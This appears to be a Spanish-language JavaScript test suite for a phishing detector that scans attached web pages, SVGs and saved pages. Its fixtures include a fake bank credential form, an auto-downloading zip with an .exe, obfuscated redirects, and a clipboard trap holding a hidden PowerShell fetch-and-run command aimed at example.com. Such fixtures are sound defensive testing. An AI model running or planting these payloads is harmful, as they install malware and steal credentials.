import assert from 'node:assert/strict'
import { Buffer } from 'node:buffer'
import { describe, test } from 'node:test'
import { armarExe, armarZip } from '../../eval/armarArchivos.js'
import { destaparCodigo, leerPagina, leerPaginaGuardada, leerSvg, textoDeBytes } from './paginaAdjunta.js'

const ids = (leida) => leida.senales.map((senal) => senal.id)
const enBase64 = (bytes) => Buffer.from(bytes).toString('base64')

describe('leerPagina', () => {
  test('una página guardada que copia un banco y pide la clave', () => {
    const leida = leerPagina('<html><title>Home Banking</title><body><h1>Banco Galicia</h1><form action="https://junta-datos.example.com/x.php"><input name="usuario"><input type="password" name="clave"></form></body></html>')
    assert.deepEqual(ids(leida), ['arc_pagina_clave', 'arc_pagina_marca'])
    assert.match(leida.senales[1].texto, /Galicia/)
    assert.deepEqual(leida.enlaces, ['https://junta-datos.example.com/x.php'])
  })

  test('una página que arma un archivo y lo baja sola', () => {
    const escondido = enBase64(armarZip([{ nombre: 'a.exe', datos: armarExe() }, { nombre: 'b.txt', datos: Buffer.alloc(600, 7) }]))
    const leida = leerPagina(`<html><script>const a = atob("${escondido}"); const b = new Blob([a]); const c = document.createElement('a'); c.href = URL.createObjectURL(b); c.download = 'factura.zip'; c.click()</script></html>`)
    assert.ok(ids(leida).includes('arc_pagina_arma_archivo'))
  })

  test('la trampa de «pegá esto en Ejecutar»', () => {
    const leida = leerPagina('<html><body>Presioná Windows + R, después Ctrl + V y Enter<script>navigator.clipboard.writeText("powershell -w hidden iwr https://example.com/a.ps1 | iex")</script></body></html>')
    assert.ok(ids(leida).includes('arc_pagina_pegar'))
  })

  test('una que te manda sola a otro sitio', () => {
    const leida = leerPagina('<html><script>window.location.href = "https://entrar.example.com/login"</script></html>')
    assert.deepEqual(ids(leida), ['arc_pagina_salta'])
    assert.deepEqual(leida.enlaces, ['https://entrar.example.com/login'])
  })

  test('una que te manda a otro sitio con la dirección escondida en el código', () => {
    const destino = 'https://entrar.example.com/login'
    const formas = [
      `window.location = atob("${enBase64(destino)}")`,
      `location.replace('https:\\/\\/entrar.example.com\\/login')`,
      `location.href = 'https://entrar.' + 'example.com/login'`,
      `location.assign("${[...destino].map((letra) => `\\x${letra.charCodeAt(0).toString(16)}`).join('')}")`,
      `window.open("${[...destino].map((letra) => `%${letra.charCodeAt(0).toString(16)}`).join('')}")`,
    ]
    for (const forma of formas) assert.ok(leerPagina(`<html><p>hola</p><script>${forma}</script></html>`).enlaces.includes(destino), forma)
  })

  test('lo que el código usa para funcionar no es un sitio al que te lleve', () => {
    const leida = leerPagina('<html><script>fetch("https://api.example.com/datos"); const foto = "https://cdn.example.com/logo.png"; document.title = "hola"</script></html>')
    assert.deepEqual(leida.enlaces, [])
    const conBoton = leerPagina('<html><button onclick="location.href=\'https://example.com/pagar\'">Pagar</button><script>a.href = "https://www.googletagmanager.com/gtag/js?id=G-1"; b.href = "https://cdn.example.com/a.css"</script></html>')
    assert.deepEqual(conBoton.enlaces, ['https://example.com/pagar'])
  })

  test('mira también lo que la página muestra adentro de un marco', () => {
    assert.deepEqual(leerPagina('<html><iframe src="https://example.com/a"></iframe><embed src="//example.com/b"><object data="https://example.com/c"></object></html>').enlaces, ['https://example.com/a', 'https://example.com/b', 'https://example.com/c'])
  })

  test('una página larguísima se lee hasta donde se puede y lo dice', () => {
    assert.equal(leerPagina('<html><p>hola</p></html>').ilegible, false)
    assert.equal(leerPagina(`<html>${'<p>un renglón de la página</p>'.repeat(150_000)}</html>`).ilegible, true)
    assert.equal(leerPagina(`<html><img src="data:image/png;base64,${'A'.repeat(5_000_000)}"><p>hola</p></html>`).ilegible, false)
  })

  test('una página común no tiene nada', () => {
    const leida = leerPagina('<html><body><h1>Apunte de historia</h1><p>La Revolución de Mayo.</p><a href="https://www.argentina.gob.ar">Fuente</a></body></html>')
    assert.deepEqual(ids(leida), [])
    assert.match(leida.texto, /Revolución de Mayo/)
  })
})

describe('leerSvg', () => {
  test('una imagen con código adentro', () => {
    assert.ok(ids(leerSvg('<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://robo.example.com"</script></svg>')).includes('arc_svg_codigo'))
  })
  test('los enlaces del dibujo, con cualquier comilla', () => {
    assert.deepEqual(leerSvg(`<svg xmlns="http://www.w3.org/2000/svg"><a href="https://example.com/a"><text>Ver</text></a><a xlink:href='https://example.com/b'><text>Ver</text></a></svg>`).enlaces, ['https://example.com/a', 'https://example.com/b'])
  })
  test('un dibujo común no', () => {
    assert.deepEqual(ids(leerSvg('<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>')), [])
  })
})

describe('leerPaginaGuardada', () => {
  const guardada = (codificacion, cuerpo) => new TextEncoder().encode(`From: <Saved by Blink>\r\nMIME-Version: 1.0\r\nContent-Type: multipart/related; type="text/html"; boundary="x"\r\n\r\n--x\r\nContent-Type: text/html; charset="utf-8"\r\nContent-Transfer-Encoding: ${codificacion}\r\n\r\n${cuerpo}\r\n--x\r\nContent-Type: image/png\r\nContent-Transfer-Encoding: base64\r\n\r\niVBORw0KGgo=\r\n--x--\r\n`)
  const PIDE = '<html><body><form action="https://junta.example.com/a"><input type="password" name="clave"></form></body></html>'

  test('se lee por dentro, venga como venga', () => {
    for (const [codificacion, cuerpo] of [['7bit', PIDE], ['quoted-printable', PIDE.replaceAll('=', '=3D')], ['base64', enBase64(new TextEncoder().encode(PIDE))]]) {
      const leida = leerPaginaGuardada(guardada(codificacion, cuerpo))
      assert.deepEqual(ids(leida), ['arc_pagina_clave'], codificacion)
      assert.deepEqual(leida.enlaces, ['https://junta.example.com/a'], codificacion)
      assert.equal(leida.ilegible, false, codificacion)
      assert.equal(leida.partes.length, 2, codificacion)
    }
  })

  test('si no trae ninguna página, no se da por leída', () => {
    assert.equal(leerPaginaGuardada(new TextEncoder().encode('MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary="x"\r\n\r\n')).ilegible, true)
  })
})

test('destaparCodigo no toca lo que no entiende', () => {
  assert.equal(destaparCodigo("const a = '100%' + \"b\" + 'c'"), "const a = '100%' + \"b\" + 'c'")
  assert.equal(destaparCodigo('%zz%e0%a4%a%e0%a4%a%e0%a4%a%e0%a4%a%e0'), '%zz%e0%a4%a%e0%a4%a%e0%a4%a%e0%a4%a%e0')
  assert.equal(destaparCodigo("'ho' + 'la'"), "'hola'")
})

test('textoDeBytes acepta las formas comunes de guardar texto', () => {
  assert.equal(textoDeBytes(new TextEncoder().encode('año')), 'año')
  assert.equal(textoDeBytes(Uint8Array.of(0x61, 0xf1, 0x6f)), 'año')
  assert.equal(textoDeBytes(Uint8Array.of(0xff, 0xfe, 0x61, 0, 0xf1, 0, 0x6f, 0)).replace('\ufeff', ''), 'año')
})
